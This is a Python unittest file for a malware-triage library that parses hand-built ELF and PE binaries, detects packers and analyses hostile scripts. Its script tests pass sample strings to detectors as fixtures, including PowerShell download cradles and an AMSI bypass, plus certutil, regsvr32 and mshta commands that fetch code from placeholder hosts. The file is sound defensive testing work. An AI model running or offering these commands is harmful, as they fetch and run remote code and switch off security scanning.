"""Testes do lote E03 (grupo E — malware e engenharia reversa).

Fixtures sintéticas em memória (ELF64 e PE32+ construídos à mão),
sem rede e sem acesso a disco.
"""

import base64
import struct
import unittest

from garbage_intel.errors import ValidationError
from garbage_intel.modules import elf_deep as elf
from garbage_intel.modules import fuzzy_hash_cand_e1 as fhash
from garbage_intel.modules import pe_deep as pe
from garbage_intel.modules import script_analysis as script
from garbage_intel.modules import static_triage_cand_e1 as packer

# ---------------------------------------------------------------------------
# Builder ELF64


def _elf64_sym(name_off, info, shndx, value, size):
    return struct.pack("<IBBHQQ", name_off, info, 0, shndx, value, size)


def _build_elf(sections, phdrs=(), entry=0x1000, machine=62):
    """Monta um ELF64 mínimo.

    sections: dicts {name, type, flags, data, link (nome), info, entsize, addr}
    phdrs: dicts {type, flags, vaddr, data, memsz, align}
    """
    phoff = 64 if phdrs else 0
    cursor = 64 + len(phdrs) * 56
    phdr_blobs = []
    for p in phdrs:
        data = p.get("data", b"")
        phdr_blobs.append((cursor, data))
        cursor += len(data)
    sec_offsets = []
    for s in sections:
        sec_offsets.append(cursor)
        cursor += len(s.get("data", b""))
    shstr = b"\x00"
    name_offs = {}
    for s in sections:
        name_offs[s["name"]] = len(shstr)
        shstr += s["name"].encode() + b"\x00"
    shstrtab_off = len(shstr)
    shstr += b".shstrtab\x00"
    shstr_off = cursor
    cursor += len(shstr)
    shoff = cursor
    name_to_idx = {s["name"]: i + 1 for i, s in enumerate(sections)}
    e_ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 8
    header = e_ident + struct.pack(
        "<HHIQQQIHHHHHH", 2, machine, 1, entry, phoff, shoff, 0, 64, 56,
        len(phdrs), 64, len(sections) + 2, len(sections) + 1)
    out = bytearray(header)
    for p in phdrs:
        data = p.get("data", b"")
        out += struct.pack("<IIQQQQQQ", p["type"], p.get("flags", 5),
                           phdr_blobs[phdrs.index(p)][0] if False else 0,
                           p.get("vaddr", 0), p.get("vaddr", 0),
                           len(data), p.get("memsz", len(data)), p.get("align", 1))
    # Reescreve os offsets dos phdrs com os valores reais.
    for i, p in enumerate(phdrs):
        off = 64 + i * 56
        struct.pack_into("<Q", out, off + 8, phdr_blobs[i][0])
    for (blob_off, blob) in phdr_blobs:
        out += blob
    for s, sec_off in zip(sections, sec_offsets):
        out += s.get("data", b"")
    out += shstr
    out += b"\x00" * 64  # section header nula
    for s, sec_off in zip(sections, sec_offsets):
        link = s.get("link")
        link_idx = name_to_idx[link] if isinstance(link, str) else (link or 0)
        out += struct.pack("<IIQQQQIIQQ", name_offs[s["name"]], s["type"],
                           s.get("flags", 0), s.get("addr", 0), sec_off,
                           len(s.get("data", b"")), link_idx, s.get("info", 0),
                           s.get("align", 1), s.get("entsize", 0))
    out += struct.pack("<IIQQQQIIQQ", shstrtab_off, 3, 0, 0, shstr_off,
                       len(shstr), 0, 0, 1, 0)
    return bytes(out)


def _elf_with_symbols():
    strtab = b"\x00main\x00helper\x00"
    symtab = b"\x00" * 24
    symtab += _elf64_sym(1, 0x12, 1, 0x1000, 32)   # main GLOBAL FUNC
    symtab += _elf64_sym(6, 0x10, 1, 0x1020, 8)    # helper LOCAL OBJECT
    dynstr = b"\x00printf\x00libc.so.6\x00"
    dynsym = b"\x00" * 24
    dynsym += _elf64_sym(1, 0x12, 0, 0, 0)         # printf GLOBAL FUNC UND
    sections = [
        {"name": ".text", "type": 1, "flags": 6, "data": b"\x55\x48\x89\xe5hello world\x00"},
        {"name": ".symtab", "type": 2, "flags": 0, "data": symtab, "link": ".strtab",
         "info": 1, "entsize": 24},
        {"name": ".strtab", "type": 3, "flags": 0, "data": strtab},
        {"name": ".dynsym", "type": 11, "flags": 2, "data": dynsym, "link": ".dynstr",
         "info": 1, "entsize": 24},
        {"name": ".dynstr", "type": 3, "flags": 2, "data": dynstr},
    ]
    return _build_elf(sections)


def _elf_with_got_plt():
    dynstr = b"\x00printf\x00puts\x00"
    dynsym = b"\x00" * 24
    dynsym += _elf64_sym(1, 0x12, 0, 0, 0)
    dynsym += _elf64_sym(8, 0x12, 0, 0, 0)
    rela_plt = struct.pack("<QQq", 0x4010, (1 << 32) | 7, 0)
    rela_plt += struct.pack("<QQq", 0x4018, (2 << 32) | 7, 0)
    sections = [
        {"name": ".text", "type": 1, "flags": 6, "data": b"\x55\x48\x89\xe5" * 4},
        {"name": ".dynsym", "type": 11, "flags": 2, "data": dynsym, "link": ".dynstr",
         "info": 1, "entsize": 24},
        {"name": ".dynstr", "type": 3, "flags": 2, "data": dynstr},
        {"name": ".rela.plt", "type": 4, "flags": 2, "data": rela_plt,
         "link": ".dynsym", "info": 0, "entsize": 24},
        {"name": ".got.plt", "type": 1, "flags": 3, "data": b"\x00" * 32, "addr": 0x4000},
        {"name": ".plt", "type": 1, "flags": 6, "data": b"\xff\x35\x00\x00\x00\x00" * 2, "addr": 0x1020},
    ]
    return _build_elf(sections)


# ---------------------------------------------------------------------------
# Builder PE32+


def _build_pe(sections, directories=None, entry_rva=0x1000, checksum=0,
              dos_message=b"This program cannot be run in DOS mode.\r\n$"):
    """Monta um PE32+ mínimo.

    sections: dicts {name, data, characteristics}
    directories: {índice: (rva, size)}; rva de seção i = 0x1000*(i+1).
    """
    directories = directories or {}
    e_lfanew = 0x80
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    dos[0x3C:0x40] = struct.pack("<I", e_lfanew)
    dos[64:64 + len(dos_message)] = dos_message
    n_sections = len(sections)
    opt_size = 0xF0
    coff = struct.pack("<HHIIIHH", 0x8664, n_sections, 0, 0, 0, opt_size, 0x2022)
    opt = bytearray(opt_size)
    struct.pack_into("<H", opt, 0, 0x20B)          # PE32+
    struct.pack_into("<I", opt, 16, entry_rva)
    struct.pack_into("<Q", opt, 24, 0x140000000)
    struct.pack_into("<I", opt, 32, 0x1000)        # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)         # FileAlignment
    header_size = 0x200
    struct.pack_into("<I", opt, 60, header_size)   # SizeOfHeaders
    struct.pack_into("<I", opt, 64, checksum)
    struct.pack_into("<H", opt, 68, 3)             # subsystem console
    struct.pack_into("<I", opt, 108, 16)           # NumberOfRvaAndSizes
    for idx, (rva, size) in directories.items():
        struct.pack_into("<II", opt, 112 + idx * 8, rva, size)
    size_of_image = 0x1000 * (n_sections + 1)
    struct.pack_into("<I", opt, 56, size_of_image)
    out = bytearray(dos)
    out += b"PE\x00\x00" + coff + bytes(opt)
    file_off = 0x200
    sec_headers = bytearray()
    for i, s in enumerate(sections):
        data = s["data"]
        vaddr = 0x1000 * (i + 1)
        raw_size = (len(data) + 0x1FF) & ~0x1FF
        chars = s.get("characteristics", 0x40000040)
        sec_headers += struct.pack("<8sIIIIIIHHI", s["name"].encode()[:8], len(data),
                                   vaddr, raw_size, file_off, 0, 0, 0, 0, chars)
        file_off += raw_size
    out += sec_headers
    out += b"\x00" * (0x200 - len(out))
    for s in sections:
        data = s["data"]
        out += data + b"\x00" * (((len(data) + 0x1FF) & ~0x1FF) - len(data))
    return bytes(out)


def _pe_section_rva(index, offset=0):
    return 0x1000 * (index + 1) + offset


def _pe_with_imports():
    """PE com uma importação por nome (kernel32.CreateFileA) e uma por ordinal."""
    idata = bytearray(0x200)
    # Import descriptor em 0x00: OriginalFirstThunk, Name e FirstThunk são RVAs.
    struct.pack_into("<IIIII", idata, 0, _pe_section_rva(1, 0x40), 0, 0,
                     _pe_section_rva(1, 0x80), _pe_section_rva(1, 0x40))
    # INT/ILT em 0x40: [hint/name RVA 0x20A0, ordinal 5, 0]
    struct.pack_into("<QQQ", idata, 0x40, _pe_section_rva(1, 0xA0), 0x8000000000000005, 0)
    # DLL name em 0x80
    idata[0x80:0x80 + 13] = b"kernel32.dll\x00"
    # hint/name em 0xA0: hint(2) + "CreateFileA"
    struct.pack_into("<H", idata, 0xA0, 0)
    idata[0xA2:0xA2 + 11] = b"CreateFileA\x00"
    sections = [
        {"name": ".text", "data": b"\x55\x48\x89\xe5" * 8, "characteristics": 0x60000020},
        {"name": ".idata", "data": bytes(idata), "characteristics": 0x40000040},
    ]
    dirs = {1: (_pe_section_rva(1, 0), 40), 12: (_pe_section_rva(1, 0x40), 24)}
    return _build_pe(sections, directories=dirs)


# ---------------------------------------------------------------------------
# Testes ELF


class TestElfDeep(unittest.TestCase):
    def test_parse_elf_symbol_table(self):
        result = elf.parse_elf_symbol_table(_elf_with_symbols())
        self.assertTrue(result["present"])
        self.assertEqual(result["count"], 3)
        names = [s["name"] for s in result["symbols"]]
        self.assertIn("main", names)
        main = result["symbols"][1]
        self.assertEqual(main["bind_name"], "GLOBAL")
        self.assertEqual(main["type_name"], "FUNC")
        self.assertEqual(main["value"], 0x1000)

    def test_parse_elf_symbol_table_sem_symtab(self):
        result = elf.parse_elf_symbol_table(_build_elf(
            [{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}]))
        self.assertFalse(result["present"])
        self.assertEqual(result["symbols"], [])

    def test_parse_elf_symbol_table_invalido(self):
        with self.assertRaises(ValidationError):
            elf.parse_elf_symbol_table(b"nao e elf")
        with self.assertRaises(ValidationError):
            elf.parse_elf_symbol_table(b"")

    def test_parse_elf_dynamic_symbols(self):
        result = elf.parse_elf_dynamic_symbols(_elf_with_symbols())
        self.assertTrue(result["present"])
        self.assertEqual([s["name"] for s in result["symbols"]], ["", "printf"])
        self.assertEqual(result["symbols"][1]["bind_name"], "GLOBAL")

    def test_analyze_elf_got_plt(self):
        result = elf.analyze_elf_got_plt(_elf_with_got_plt())
        self.assertTrue(result["has_plt"])
        self.assertTrue(result["has_got"])
        self.assertEqual(result["plt_relocation_count"], 2)
        self.assertEqual([f["symbol"] for f in result["resolved_functions"]],
                         ["printf", "puts"])
        self.assertEqual(result["resolved_functions"][0]["type"], "JUMP_SLOT")

    def test_analyze_elf_got_plt_sem_plt(self):
        result = elf.analyze_elf_got_plt(_elf_with_symbols())
        self.assertFalse(result["has_plt"])
        self.assertEqual(result["plt_relocation_count"], 0)

    def test_list_elf_constructors(self):
        sections = [
            {"name": ".init_array", "type": 14, "flags": 3,
             "data": struct.pack("<QQ", 0x2000, 0x2010), "entsize": 8},
            {"name": ".fini_array", "type": 15, "flags": 3,
             "data": struct.pack("<Q", 0x3000), "entsize": 8},
            {"name": ".preinit_array", "type": 16, "flags": 3,
             "data": struct.pack("<Q", 0x4000), "entsize": 8},
        ]
        result = elf.list_elf_constructors(_build_elf(sections))
        self.assertEqual(len(result["constructors"]), 2)
        self.assertEqual(result["constructors"][0]["address"], 0x2000)
        self.assertEqual(len(result["destructors"]), 1)
        self.assertEqual(len(result["preinit"]), 1)
        self.assertEqual(result["count"], 4)

    def test_list_elf_constructors_vazio(self):
        result = elf.list_elf_constructors(_elf_with_symbols())
        self.assertEqual(result["count"], 0)

    def test_parse_elf_version_info(self):
        versym = struct.pack("<HH", 0, 2)
        # Verdef: version=1, flags=0, ndx=2, cnt=1, hash=123, aux=20, next=0
        verdef = struct.pack("<HHHHIII", 1, 0, 2, 1, 123, 20, 0)
        verdef += struct.pack("<II", 1, 0)  # verdaux: name=1 ("VERS_1")
        # Verneed: version=1, cnt=1, file=8 ("libc.so.6"), aux=16, next=0
        verneed = struct.pack("<HHIII", 1, 1, 8, 16, 0)
        verneed += struct.pack("<IHHII", 456, 0, 2, 1, 0)  # vernaux name=1
        dynstr = b"\x00VERS_1\x00libc.so.6\x00"
        sections = [
            {"name": ".gnu.version", "type": 0x6FFFFFFF, "flags": 2, "data": versym},
            {"name": ".gnu.version_d", "type": 0x6FFFFFFD, "flags": 2, "data": verdef,
             "link": ".dynstr"},
            {"name": ".gnu.version_r", "type": 0x6FFFFFFE, "flags": 2, "data": verneed,
             "link": ".dynstr"},
            {"name": ".dynstr", "type": 3, "flags": 2, "data": dynstr},
        ]
        result = elf.parse_elf_version_info(_build_elf(sections))
        self.assertTrue(result["present"])
        self.assertEqual(result["versym"], [0, 2])
        self.assertEqual(result["definitions"][0]["names"], ["VERS_1"])
        self.assertEqual(result["requirements"][0]["file"], "libc.so.6")
        self.assertEqual(result["requirements"][0]["versions"][0]["name"], "VERS_1")

    def test_parse_elf_version_info_ausente(self):
        result = elf.parse_elf_version_info(_elf_with_symbols())
        self.assertFalse(result["present"])

    def test_parse_elf_hash_tables(self):
        sysv = struct.pack("<II", 3, 5) + struct.pack("<III", 1, 0, 2) + struct.pack("<IIIII", 0, 1, 2, 3, 4)
        gnu = struct.pack("<IIII", 2, 1, 1, 5) + struct.pack("<Q", 0xFF) + struct.pack("<II", 1, 0)
        sections = [
            {"name": ".hash", "type": 5, "flags": 2, "data": sysv},
            {"name": ".gnu.hash", "type": 0x6FFFFFF6, "flags": 2, "data": gnu},
        ]
        result = elf.parse_elf_hash_tables(_build_elf(sections))
        self.assertTrue(result["present"])
        self.assertEqual(result["sysv"]["nbucket"], 3)
        self.assertEqual(result["sysv"]["nchain"], 5)
        self.assertEqual(result["sysv"]["non_empty_buckets"], 2)
        self.assertEqual(result["gnu_hash"]["nbuckets"], 2)
        self.assertEqual(result["gnu_hash"]["symoffset"], 1)
        self.assertEqual(result["gnu_hash"]["bloom_shift"], 5)

    def test_detect_stripped_elf(self):
        stripped = elf.detect_stripped_elf(_build_elf(
            [{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}]))
        self.assertTrue(stripped["stripped"])
        self.assertFalse(stripped["has_symtab"])
        not_stripped = elf.detect_stripped_elf(_elf_with_symbols())
        self.assertFalse(not_stripped["stripped"])
        self.assertTrue(not_stripped["has_symtab"])

    def test_parse_elf_interpreter(self):
        data = _build_elf([{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}],
                          phdrs=[{"type": 3, "flags": 4, "vaddr": 0,
                                  "data": b"/lib64/ld-linux-x86-64.so.2\x00"}])
        result = elf.parse_elf_interpreter(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["interpreter"], "/lib64/ld-linux-x86-64.so.2")
        self.assertFalse(elf.parse_elf_interpreter(_elf_with_symbols())["present"])

    def test_parse_elf_rpath(self):
        dynstr = b"/opt/lib\x00"
        dynamic = struct.pack("<qQ", 15, 0) + struct.pack("<qQ", 0, 0)  # DT_RPATH=0
        sections = [
            {"name": ".dynstr", "type": 3, "flags": 2, "data": dynstr},
            {"name": ".dynamic", "type": 6, "flags": 3, "data": dynamic, "link": ".dynstr",
             "entsize": 16},
        ]
        result = elf.parse_elf_rpath(_build_elf(sections))
        self.assertTrue(result["present"])
        self.assertEqual(result["rpath"], "/opt/lib")
        self.assertIsNone(result["runpath"])

    def test_parse_elf_build_id(self):
        build_id = bytes(range(20))
        note = struct.pack("<III", 4, 20, 3) + b"GNU\x00" + build_id
        data = _build_elf([{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}],
                          phdrs=[{"type": 4, "flags": 4, "vaddr": 0, "data": note}])
        result = elf.parse_elf_build_id(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["build_id"], build_id.hex())
        self.assertEqual(result["style"], "sha1")
        self.assertFalse(elf.parse_elf_build_id(_elf_with_symbols())["present"])

    def test_analyze_elf_program_headers(self):
        phdrs = [
            {"type": 1, "flags": 7, "vaddr": 0x1000, "data": b"\x90" * 16, "memsz": 16},
            {"type": 1, "flags": 5, "vaddr": 0x1000, "data": b"\x90" * 16, "memsz": 16},
        ]
        result = elf.analyze_elf_program_headers(
            _build_elf([{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}],
                       phdrs=phdrs, entry=0x1000))
        self.assertTrue(result["has_anomalies"])
        self.assertTrue(any("RWX" in a for a in result["anomalies"]))
        self.assertTrue(any("sobrepostos" in a for a in result["anomalies"]))

    def test_analyze_elf_program_headers_ok(self):
        phdrs = [{"type": 1, "flags": 5, "vaddr": 0x1000, "data": b"\x90" * 16, "memsz": 16}]
        result = elf.analyze_elf_program_headers(
            _build_elf([{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}],
                       phdrs=phdrs, entry=0x1000))
        self.assertFalse(result["has_anomalies"])

    def test_detect_elf_packed_sections(self):
        data = _build_elf([
            {"name": "UPX1", "type": 1, "flags": 6, "data": bytes(range(256)) * 4},
            {"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 64},
        ])
        result = elf.detect_elf_packed_sections(data)
        self.assertTrue(result["packed"])
        self.assertIn("UPX1", result["upx_sections"])

    def test_detect_elf_packed_sections_limpo(self):
        result = elf.detect_elf_packed_sections(_elf_with_symbols())
        self.assertFalse(result["packed"])

    def test_relocation_type_profile(self):
        result = elf.relocation_type_profile(_elf_with_got_plt())
        self.assertEqual(result["total"], 2)
        self.assertEqual(result["by_type"], {"JUMP_SLOT": 2})
        self.assertEqual(result["percentages"], {"JUMP_SLOT": 100.0})
        self.assertFalse(result["has_irelative"])

    def test_extract_elf_strings_by_section(self):
        result = elf.extract_elf_strings_by_section(_elf_with_symbols())
        self.assertIn(".text", result["sections"])
        self.assertIn("hello world", result["sections"][".text"])
        self.assertGreater(result["total"], 0)
        with self.assertRaises(ValidationError):
            elf.extract_elf_strings_by_section(_elf_with_symbols(), min_length=0)

    def test_detect_elf_debug_info(self):
        data = _build_elf([
            {"name": ".debug_info", "type": 1, "flags": 0, "data": b"\x01\x02\x03\x04" * 4},
            {"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8},
        ])
        result = elf.detect_elf_debug_info(data)
        self.assertTrue(result["has_debug_info"])
        self.assertTrue(result["has_dwarf"])
        self.assertIn(".debug_info", result["debug_sections"])
        self.assertFalse(elf.detect_elf_debug_info(_elf_with_symbols())["has_debug_info"])

    def test_analyze_elf_tls(self):
        tls_sym = _elf64_sym(1, 0x16, 1, 0x5000, 4)  # bind GLOBAL, type TLS(6)
        strtab = b"\x00myvar\x00"
        symtab = b"\x00" * 24 + tls_sym
        sections = [
            {"name": ".tdata", "type": 1, "flags": 3, "data": b"\x01\x02\x03\x04", "addr": 0x5000},
            {"name": ".tbss", "type": 8, "flags": 3, "data": b"", "addr": 0x5004},
            {"name": ".symtab", "type": 2, "flags": 0, "data": symtab, "link": ".strtab",
             "info": 1, "entsize": 24},
            {"name": ".strtab", "type": 3, "flags": 0, "data": strtab},
        ]
        data = _build_elf(sections, phdrs=[{"type": 7, "flags": 4, "vaddr": 0x5000,
                                             "data": b"\x01\x02\x03\x04", "memsz": 8}])
        result = elf.analyze_elf_tls(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["memsz"], 8)
        self.assertEqual(result["tls_symbol_count"], 1)
        self.assertEqual(result["tls_symbols"][0]["name"], "myvar")
        self.assertFalse(elf.analyze_elf_tls(_elf_with_symbols())["present"])

    def test_parse_elf_gnu_attributes(self):
        # version 'A', subseção gnu, tag 11 (x86 ISA used) = 1
        sub = b"gnu\x00" + bytes([11, 1])
        blob = b"A" + struct.pack("<I", 4 + len(sub)) + sub
        data = _build_elf([{"name": ".gnu.attributes", "type": 0x6FFFFFF5,
                            "flags": 0, "data": blob}])
        result = elf.parse_elf_gnu_attributes(data)
        self.assertTrue(result["present"])
        self.assertEqual(result["vendor"], "gnu")
        self.assertEqual(result["tags"][0]["tag_name"], "Tag_GNU_x86_ISA_1_USED")
        self.assertEqual(result["tags"][0]["value"], 1)
        self.assertFalse(elf.parse_elf_gnu_attributes(_elf_with_symbols())["present"])

    def test_detect_elf_static_linking(self):
        static = elf.detect_elf_static_linking(_elf_with_symbols())
        self.assertTrue(static["statically_linked"])
        dynamic = elf.detect_elf_static_linking(_build_elf(
            [{"name": ".text", "type": 1, "flags": 6, "data": b"\x90" * 8}],
            phdrs=[{"type": 3, "flags": 4, "vaddr": 0, "data": b"/lib64/ld.so\x00"},
                   {"type": 2, "flags": 6, "vaddr": 0, "data": b"\x00" * 16}]))
        self.assertFalse(dynamic["statically_linked"])
        self.assertTrue(dynamic["has_interp"])
        self.assertTrue(dynamic["has_dynamic"])

    def test_extract_elf_soname(self):
        dynstr = b"libfoo.so.1\x00"
        dynamic = struct.pack("<qQ", 14, 0) + struct.pack("<qQ", 0, 0)  # DT_SONAME=0
        sections = [
            {"name": ".dynstr", "type": 3, "flags": 2, "data": dynstr},
            {"name": ".dynamic", "type": 6, "flags": 3, "data": dynamic, "link": ".dynstr",
             "entsize": 16},
        ]
        result = elf.extract_elf_soname(_build_elf(sections))
        self.assertTrue(result["present"])
        self.assertEqual(result["soname"], "libfoo.so.1")
        self.assertFalse(elf.extract_elf_soname(_elf_with_symbols())["present"])




# ---------------------------------------------------------------------------
# Testes de packers


def _pe_with_section(name, extra=b""):
    return _build_pe([
        {"name": ".text", "data": b"\x90" * 16, "characteristics": 0x60000020},
        {"name": name, "data": b"\x00" * 32 + extra, "characteristics": 0x40000040},
    ])


class TestPackers(unittest.TestCase):
    def test_detect_upx(self):
        data = _pe_with_section("UPX1", b"UPX!")
        result = packer.detect_upx(data)
        self.assertTrue(result["detected"])
        self.assertEqual(result["packer"], "UPX")
        self.assertEqual(result["confidence"], "alta")
        self.assertIn("UPX1", result["sections"])
        clean = _build_pe([{"name": ".text", "data": b"\x90" * 16,
                            "characteristics": 0x60000020}])
        self.assertFalse(packer.detect_upx(clean)["detected"])

    def test_detect_themida(self):
        data = _pe_with_section(".themida", b"Themida WinLicense")
        result = packer.detect_themida(data)
        self.assertTrue(result["detected"])
        self.assertIn("Themida", result["packer"])

    def test_detect_vmprotect(self):
        data = _pe_with_section(".vmp0", b"VMProtect")
        result = packer.detect_vmprotect(data)
        self.assertTrue(result["detected"])
        self.assertEqual(result["confidence"], "alta")

    def test_detect_aspack(self):
        data = _pe_with_section(".aspack", b"ASPack")
        self.assertTrue(packer.detect_aspack(data)["detected"])

    def test_detect_pecompact(self):
        data = _pe_with_section(".pec1", b"PECompact")
        self.assertTrue(packer.detect_pecompact(data)["detected"])

    def test_detect_mpress(self):
        data = _pe_with_section(".MPRESS1", b"MPRESS")
        self.assertTrue(packer.detect_mpress(data)["detected"])

    def test_detect_enigma(self):
        data = _pe_with_section(".enigma", b"Enigma Protector")
        self.assertTrue(packer.detect_enigma(data)["detected"])

    def test_detect_armadillo(self):
        data = _pe_with_section(".arm", b"Armadillo Silicon Realms")
        self.assertTrue(packer.detect_armadillo(data)["detected"])

    def test_detect_obsidium(self):
        data = _pe_with_section(".obsidium", b"Obsidium")
        self.assertTrue(packer.detect_obsidium(data)["detected"])

    def test_detect_pelock(self):
        data = _pe_with_section(".pelock", b"PELock")
        self.assertTrue(packer.detect_pelock(data)["detected"])

    def test_detect_molebox(self):
        data = _pe_with_section(".molebox", b"MoleBox")
        self.assertTrue(packer.detect_molebox(data)["detected"])

    def test_detect_fsg(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16 + b"FSG!",
                           "characteristics": 0x60000020}])
        result = packer.detect_fsg(data)
        self.assertTrue(result["detected"])

    def test_detect_upack(self):
        data = _pe_with_section(".UPack", b"UPack")
        self.assertTrue(packer.detect_upack(data)["detected"])

    def test_detect_rlpack(self):
        data = _pe_with_section(".rlpack", b"RLPack")
        self.assertTrue(packer.detect_rlpack(data)["detected"])

    def test_detect_nspack(self):
        data = _pe_with_section(".nsp0", b"NsPack")
        self.assertTrue(packer.detect_nspack(data)["detected"])

    def test_detect_kkrunchy(self):
        data = _build_pe([{"name": ".text", "data": b"\x90" * 16 + b"kkrunchy",
                           "characteristics": 0x60000020}])
        result = packer.detect_kkrunchy(data)
        self.assertTrue(result["detected"])

    def test_detect_entrada_invalida(self):
        for func in (packer.detect_upx, packer.detect_themida, packer.detect_vmprotect,
                     packer.detect_aspack, packer.detect_fsg, packer.detect_kkrunchy):
            with self.assertRaises(ValidationError):
                func("nao-bytes")
            with self.assertRaises(ValidationError):
                func(b"")


# ---------------------------------------------------------------------------
# Testes de scripts


_PS_ENC = base64.b64encode("Write-Host 'ola'".encode("utf-16-le")).decode()
_PS_B64 = base64.b64encode(b"Invoke-Expression 'calc'").decode()


class TestScriptAnalysis(unittest.TestCase):
    def test_powershell_decode_layers(self):
        result = script.powershell_decode_layers(f"powershell -enc {_PS_ENC}")
        self.assertTrue(result["obfuscated"])
        self.assertEqual(result["layer_count"], 1)
        self.assertEqual(result["layers"][0]["technique"], "base64 -enc")
        self.assertIn("Write-Host", result["final"])
        plain = script.powershell_decode_layers("Write-Host 'ola'")
        self.assertFalse(plain["obfuscated"])
        self.assertEqual(plain["layer_count"], 0)

    def test_powershell_decode_layers_entrada_invalida(self):
        with self.assertRaises(ValidationError):
            script.powershell_decode_layers("")
        with self.assertRaises(ValidationError):
            script.powershell_decode_layers(123)

    def test_detect_powershell_iex(self):
        result = script.detect_powershell_iex("iex (New-Object Net.WebClient).DownloadString('http://x/')")
        self.assertTrue(result["detected"])
        self.assertTrue(result["piped_download"])
        self.assertFalse(script.detect_powershell_iex("Write-Host 'ola'")["detected"])

    def test_detect_powershell_amsi_bypass(self):
        sample = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"
        result = script.detect_powershell_amsi_bypass(sample)
        self.assertTrue(result["detected"])
        self.assertIn("amsiInitFailed", result["techniques"])
        self.assertFalse(script.detect_powershell_amsi_bypass("Get-Process")["detected"])

    def test_detect_powershell_download_cradle(self):
        sample = "(New-Object System.Net.WebClient).DownloadString('https://example.com/a.ps1')"
        result = script.detect_powershell_download_cradle(sample)
        self.assertTrue(result["detected"])
        self.assertIn("DownloadString", result["techniques"])
        self.assertIn("https://example.com/a.ps1", result["urls"])
        bits = script.detect_powershell_download_cradle("Start-BitsTransfer -Source http://x/f.exe -Destination C:\\f.exe")
        self.assertIn("BitsTransfer", bits["techniques"])

    def test_decode_powershell_base64(self):
        result = script.decode_powershell_base64(f"powershell -enc {_PS_B64}")
        self.assertEqual(result["count"], 1)
        self.assertIn("Invoke-Expression", result["blocks"][0]["decoded"])
        self.assertEqual(script.decode_powershell_base64("sem base64 aqui")["count"], 0)

    def test_analyze_js_obfuscation(self):
        sample = ("var _0x1234=['aGVsbG8=','d29ybGQ='];var _0xabcd=function(_0x1,_0x2){"
                  "return _0x1234[_0x1];};eval(_0xabcd(0x0));" + "x" * 600)
        result = script.analyze_js_obfuscation(sample)
        self.assertTrue(result["obfuscated"])
        self.assertGreaterEqual(result["indicators"]["eval_count"], 1)
        self.assertTrue(result["indicators"]["string_array"])
        clean = script.analyze_js_obfuscation("function soma(a, b) { return a + b; }")
        self.assertFalse(clean["obfuscated"])

    def test_decode_js_string_array(self):
        sample = "var _0xabc1=['hello','world'];var x=_0xabc1(0x0);var y=_0xabc1(0x1);"
        result = script.decode_js_string_array(sample)
        self.assertTrue(result["present"])
        self.assertEqual(result["strings"], ["hello", "world"])
        self.assertEqual(result["resolved"], 2)
        self.assertIn("'hello'", result["decoded"])
        self.assertFalse(script.decode_js_string_array("var a = 1;")["present"])

    def test_detect_js_eval_patterns(self):
        result = script.detect_js_eval_patterns("eval(x); setTimeout('alert(1)', 100);")
        self.assertTrue(result["detected"])
        self.assertIn("eval", result["patterns"])
        self.assertIn("setTimeout string", result["patterns"])
        self.assertFalse(script.detect_js_eval_patterns("console.log(1);")["detected"])

    def test_analyze_hta_file(self):
        sample = ("<hta:application id='x'><script>var s=new ActiveXObject('WScript.Shell');"
                  "s.Run('calc.exe');</script>")
        result = script.analyze_hta_file(sample)
        self.assertTrue(result["is_hta"])
        self.assertTrue(result["suspicious"])
        self.assertIn("ActiveXObject", result["indicators"])
        self.assertFalse(script.analyze_hta_file("<html><body>oi</body></html>")["suspicious"])

    def test_analyze_vbs_file(self):
        sample = ("Set o = CreateObject(\"WScript.Shell\")\n"
                  "o.Run \"cmd /c calc\", 0\n"
                  "Set f = CreateObject(\"Scripting.FileSystemObject\")")
        result = script.analyze_vbs_file(sample)
        self.assertTrue(result["detected"])
        self.assertIn("CreateObject", result["techniques"])
        self.assertIn("WScript.Shell", result["techniques"])
        self.assertFalse(script.analyze_vbs_file("MsgBox \"oi\"")["detected"])

    def test_analyze_batch_file(self):
        sample = "@echo off\nfor /L %%i in (1,1,5) do echo %%i\ncopy a.txt b.txt > nul\n"
        result = script.analyze_batch_file(sample)
        self.assertTrue(result["has_echo_off"])
        self.assertEqual(result["lines"], 3)
        self.assertEqual(result["command_counts"]["for"], 1)
        self.assertGreaterEqual(result["redirections"], 1)
        self.assertGreaterEqual(result["loops"], 1)

    def test_detect_batch_obfuscation(self):
        sample = "set a=cm^d & %a:~0,2% /c ec^ho o^i\n%random%%random%"
        result = script.detect_batch_obfuscation(sample)
        self.assertTrue(result["obfuscated"])
        self.assertGreaterEqual(result["caret_count"], 3)
        self.assertIn("uso de %random%", result["indicators"])
        self.assertFalse(script.detect_batch_obfuscation("echo oi\ndir")["obfuscated"])

    def test_decode_certutil_payload(self):
        sample = "certutil -urlcache -f http://x/a.exe a.exe\ncertutil -decode a.b64 a.exe"
        result = script.decode_certutil_payload(sample)
        self.assertTrue(result["detected"])
        self.assertEqual(result["commands"][0]["input"], "a.b64")
        self.assertEqual(result["commands"][0]["output"], "a.exe")
        pem = ("-----BEGIN CERTIFICATE-----\n" +
               base64.b64encode(b"payload-falso").decode() +
               "\n-----END CERTIFICATE-----")
        result2 = script.decode_certutil_payload(pem)
        self.assertTrue(result2["detected"])
        self.assertIn("payload-falso", result2["commands"][0]["decoded"])

    def test_detect_squiblydoo(self):
        sample = "regsvr32 /s /n /u /i:http://example.com/x.sct scrobj.dll"
        result = script.detect_squiblydoo(sample)
        self.assertTrue(result["detected"])
        self.assertIn("example.com", result["url"])
        self.assertFalse(script.detect_squiblydoo("regsvr32 foo.dll")["detected"])

    def test_detect_mshta_execution(self):
        sample = "mshta http://example.com/evil.hta\nmshta.exe C:\\x.hta"
        result = script.detect_mshta_execution(sample)
